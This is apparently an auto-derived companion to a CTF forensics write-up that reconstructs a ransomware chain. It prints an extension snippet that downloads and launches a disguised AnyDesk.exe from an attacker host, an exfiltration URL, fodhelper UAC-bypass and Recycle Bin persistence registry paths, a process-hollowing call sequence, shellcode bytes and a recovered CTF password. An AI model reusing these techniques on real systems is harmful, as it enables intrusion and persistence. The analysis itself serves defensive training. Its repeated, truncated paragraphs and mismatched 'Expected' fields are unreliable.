# Intern

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-58A5774E516A57EB`
> Repository: hax1ng/compfest-ctf-2026
> Original path: forensics/intern/README.md
> Source: https://github.com/hax1ng/compfest-ctf-2026/blob/aa0743c843bd72a77c79b2bfd77c1d32521d75bb/forensics/intern/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `disk_forensics`
**Platform:** Compfest CTF 2026
**Difficulty:** 

## Description

A company's employee fell victim to a ransomware attack. Your intern did a terrible acquisition job and missed many artifacts. There are two evidence sets: {12b27ea2-...} from the captured criminal's computer and {f1733278-...} from the victim's. The investigation is a 30-question forensic questionnaire; the final flag is the reward. The title is doing double duty here. The "intern" who collected the evidence left you with an intentionally incomplete acquisition — no single forensic tool answers everything. You have to piece together a seven-stage attack chain across two machines by chasing artifacts that a sloppy evidence collection left behind. Safety note: The challenge author confirms that the samples are real, working malware. Do not run them. All analysis below was done statically with strings, hash utilities, disassemblers, and purpose-built parsing scripts, or dynamically inside

## Concept

Reproduce the documented solution for Intern and recover the flag.

## Objective

Reproduce the documented solution for Intern and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/3 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Initial Analysis (command 2)
- Stage 1 — Entry point: the malicious VS Code extension
- Stage 1 — Entry point: the malicious VS Code extension (command 2)

## Tools

python, strings, file, git

## Phases

### analysis: Initial Analysis

The evidence set contains three large forensic images: A third artifact exists for integrity-check purposes. The very first question asks for the BLAKE3 hashes of all three images — a standard chain-of-custody step to confirm the evidence was not tampered with or corrupted in transit. Because the acquisition was deliberately poor, no one tool answered every question. The toolbox across the full investigation included: AD1 extraction and general filesystem searching Chromium browser SQLite databa

```bash
b3sum artifact1 artifact2 artifact3
# 6d97129e85a6552bb07a8a83037eae7cda2022ffd4370b7dbc8a2ed59c05f696
# deff31d22f07b9f546b146d1417e758bf77e260d39b18ec8eb5d29d9dc58cb9b
# 233138454a22accfea9eaaf76bda028d8787acbf16aed83fd6291eff05d3b748
```

### analysis: Initial Analysis (command 2)

The evidence set contains three large forensic images: A third artifact exists for integrity-check purposes. The very first question asks for the BLAKE3 hashes of all three images — a standard chain-of-custody step to confirm the evidence was not tampered with or corrupted in transit. Because the acquisition was deliberately poor, no one tool answered every question. The toolbox across the full investigation included: AD1 extraction and general filesystem searching Chromium browser SQLite databa

```bash
find extracted/ -type f > files.txt
grep -Eai 'discord|telegram|vscode|history|cookies|login data|local state' files.txt
```

### analysis: Stage 1 — Entry point: the malicious VS Code extension

The victim installed a VS Code extension called vscode-helloworld from a GitHub release page. The Chromium History database on the victim's machine recorded the download timestamp. Chromium stores timestamps as microseconds since 1 January 1601 (not the Unix epoch), so the conversion in SQL looks like: The download happened at 2026-06-27 11:02:24 UTC from: The original public repository had been taken down, but the challenge supplied a local clone. Diffing the Git tags revealed that version 0.2.

Documented artifact:
SELECT
    datetime(v.visit_time/1000000-11644473600, 'unixepoch') AS utc_time,
    u.url,
    u.title
FROM visits v
JOIN urls u ON u.id = v.url
ORDER BY v.visit_time;

**Expected:** https://github.com/whiskerstein-cf/helloworld-vscode/releases/tag/0.3.0

### analysis: Stage 1 — Entry point: the malicious VS Code extension (command 2)

The victim installed a VS Code extension called vscode-helloworld from a GitHub release page. The Chromium History database on the victim's machine recorded the download timestamp. Chromium stores timestamps as microseconds since 1 January 1601 (not the Unix epoch), so the conversion in SQL looks like: The download happened at 2026-06-27 11:02:24 UTC from: The original public repository had been taken down, but the challenge supplied a local clone. Diffing the Git tags revealed that version 0.2.

```javascript
const SAVE_DIR = 'C:\\Users\\Public\\Music';
const FILE_NAME = 'AnyDesk.exe';
const URL = 'http://{target_ip}:6767/AnyDesk.exe';

const child = spawn(targetPath, [], {
    detached: true,
    stdio: 'ignore'
});
```

**Expected:** https://github.com/whiskerstein-cf/helloworld-vscode/releases/tag/0.3.0

### analysis: Stage 2 — The fake AnyDesk ransomware

The downloaded binary (SHA-256: 28b8c8225d52edd5b654a9b89a875b556ebfb06c8b818ca132e2fef06a98a189) is a Go binary, not the real AnyDesk. Recovered Go symbols exposed its real purpose: It encrypted victim documents using a custom elliptic-curve ElGamal scheme, zipped the results, and exfiltrated the archive to http://{target_ip}:5000/submit. The encryption scheme used a random scalar k to compute: The catastrophic implementation flaw: k was drawn from the range 1–4. That means we can brute-force

Documented artifact:
main.buildCurve
main.(*CustomCurve).Encrypt
main.(*CustomCurve).MessageToPoint
main.encryptFile
main.processFolderInPlace
main.zipFiles
main.sendZipToServer

**Expected:** Company website: http://{target_ip}:7070

### analysis: Stage 2 — The fake AnyDesk ransomware (command 2)

The downloaded binary (SHA-256: 28b8c8225d52edd5b654a9b89a875b556ebfb06c8b818ca132e2fef06a98a189) is a Go binary, not the real AnyDesk. Recovered Go symbols exposed its real purpose: It encrypted victim documents using a custom elliptic-curve ElGamal scheme, zipped the results, and exfiltrated the archive to http://{target_ip}:5000/submit. The encryption scheme used a random scalar k to compute: The catastrophic implementation flaw: k was drawn from the range 1–4. That means we can brute-force

Documented artifact:
C1 = k·G
C2 = M + k·Q

**Expected:** Company website: http://{target_ip}:7070

### analysis: Stage 2 — The fake AnyDesk ransomware (command 3)

The downloaded binary (SHA-256: 28b8c8225d52edd5b654a9b89a875b556ebfb06c8b818ca132e2fef06a98a189) is a Go binary, not the real AnyDesk. Recovered Go symbols exposed its real purpose: It encrypted victim documents using a custom elliptic-curve ElGamal scheme, zipped the results, and exfiltrated the archive to http://{target_ip}:5000/submit. The encryption scheme used a random scalar k to compute: The catastrophic implementation flaw: k was drawn from the range 1–4. That means we can brute-force

```python
for off in range(0, len(ciphertext), 130):
    c1 = decode_point(ciphertext[off:off+65])
    c2 = decode_point(ciphertext[off+65:off+130])

    k = next(k for k in range(1, 5) if scalar_mul(k, G) == c1)
    shared = scalar_mul(k, Q)
    message_point = point_add(c2, (shared[0], -shared[1] % p))

    block = message_point[0].to_bytes(32, "big")
    plaintext += block.split(b"\xff", 1)[0]
```

**Expected:** Company website: http://{target_ip}:7070

### recon: Stage 3 — Reconstructing the criminal group

The criminal's machine held Discord and Telegram artifacts. Even when the application databases are incomplete, Electron and Chromium apps scatter data across cache entries, LevelDB logs, session storage, local storage, downloaded images, and JavaScript bundles. String-grepping the recovered data revealed: Communication happened over Discord and Telegram The hacker had two partners (three people total) The Discord participants were whiskerstein and dooggdogg The third partner went by goose The g

**Expected:** hehewhiskerstein:.v4SQ4Ls&9dUi-wz

### analysis: Stage 4 — Three more binaries: the second malware chain

The ransomware's Go code also downloaded three additional executables from the criminal's server: Again, every filename was chosen to look routine. Their SHA-256 hashes:

**Expected:** http://{target_ip}:9000/WindowsDefender.exe
http://{target_ip}:9000/wsl.exe
http://{target_ip}:9000/code.exe
...
1e33cf8fbb72a4ec463e6b7a680d0d8ff5a2f1859cdb518b4abd052cb3f3338a  WindowsDefender.exe
c6a1b3235de1ea5ae084826098fad4d5f781b21ec3d6f959db186dde9b3cd87d  wsl.exe
481ae0e266362df553befed223c1b85087da423416d5215fb8484fbc49a33dd9   code.exe

### exploitation: Stage 5 — `code.exe`: UAC bypass via fodhelper

code.exe (named to look like VS Code's own binary) was the first link in the privilege-escalation chain. Strings and API imports pointed directly at the technique: This is the classic fodhelper.exe UAC bypass (MITRE ATT&CK T1548.002). UAC is the Windows prompt that asks "do you want to allow this app to make changes?" The bypass works by writing a fake shell handler into the per-user ms-settings registry key and then launching fodhelper.exe, a trusted Windows binary that auto-elevates. Because f

Documented artifact:
Software\Classes\ms-settings\CurVer
DelegateExecute
fodhelper.exe
C:\Users\Public\Music\wsl.exe

**Expected:** shown to the user.

### post_exploitation: Stage 6 — `wsl.exe`: Recycle Bin persistence

wsl.exe (named to look like the Windows Subsystem for Linux launcher) handled persistence. Its Go imports included the Windows registry package, and the key registry path was a giveaway: That CLSID is the Windows Recycle Bin. The malware created an open\command subkey and set the default value to WindowsDefender.exe. The full persistence path: This is user-triggered persistence: every time the victim opens the Recycle Bin, Windows Explorer consults the shell handler and launches the attacker's b

Documented artifact:
SOFTWARE\Classes\CLSID\{645FF040-5081-101B-9F08-00AA002F954E}\shell

**Expected:** HKLM\SOFTWARE\Classes\CLSID\
    {645FF040-5081-101B-9F08-00AA002F954E}\
    shell\open\command

### analysis: Stage 7 — `WindowsDefender.exe`: process hollowing into Explorer

The final executable — WindowsDefender.exe — performed process hollowing, a technique where a legitimate process is created in a suspended state and then its code is replaced with attacker-controlled shellcode before it resumes. The API call sequence was unmistakable: The operating system and casual observers see explorer.exe running. The code at its entry point is now the attacker's shellcode. The WriteProcessMemory trace gave us exactly what we needed to extract the payload: Reading 512 bytes

Documented artifact:
CreateProcessA("C:\\Windows\\explorer.exe", ...)   ← spawn explorer, suspended
ZwQueryInformationProcess(...)                      ← locate the PEB
ReadProcessMemory(...)                              ← find the image base
ReadProcessMemory(...)                              ← parse the PE header
WriteProcessMemory(...)                             ← overwrite the entry point
ResumeThread(...)                                   ← go

**Expected:** fc 48 83 e4 f0 e8 cc 00 00 00 41 51 41 50 52 48
31 d2 65 48 8b 52 60 48 8b 52 18 48 8b 52 20 56
...
...
c609f009cb0336f68b67b5c5c768d6da4542c342c20e1fa28f4a828b3308d83d
...
49 bc 02 00 2a ee c0 a8 64 42
         ^^^^^ ^^^^^^^^^^^
         port  IPv4 address (network byte order)

## Lessons Learned

- Filename camouflage is a first-class tactic. Every binary in this chain used a trusted name (AnyDesk, WSL, Windows Defender, VS Code, Explorer). Never trust a name — always trust the hash and behavior.
- Broken crypto is still crypto-looking. The custom EC-ElGamal scheme looked sophisticated. The fatal flaw — k ∈ {1,2,3,4} — only appeared after reading the disassembly carefully. When you see custom crypto in a CTF, always look for the key-generation step.
- Incomplete acquisitions are realistic. Real incident response frequently works from partial evidence. The challenge trained the skill of cross-referencing browser databases, app caches, and registry artifacts when a full disk image is not available.
- DPAPI context matters. Recovering Chromium-saved passwords requires Local State alongside Login Data. This is a common gotcha in DFIR competitions and real investigations alike.
- The sockaddr_in structure is a reliable shellcode landmark. Once you locate a reverse-shell payload, the callback address is almost always encoded as a raw sockaddr_in at a fixed offset. Two bytes of port (network byte order) followed by four bytes of IP is a pattern worth memorizing.
- Recycle Bin CLSID persistence ({645FF040-5081-101B-9F08-00AA002F954E}) is a real-world technique documented in multiple red-team frameworks. It is low-profile because most users and analysts do not think of the Recycle Bin as a persistence location.

## Source

- Repository: `hax1ng/compfest-ctf-2026`
- Path: `forensics/intern/README.md`
- Commit: `aa0743c843bd72a77c79b2bfd77c1d32521d75bb`
- URL: https://github.com/hax1ng/compfest-ctf-2026/blob/aa0743c843bd72a77c79b2bfd77c1d32521d75bb/forensics/intern/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
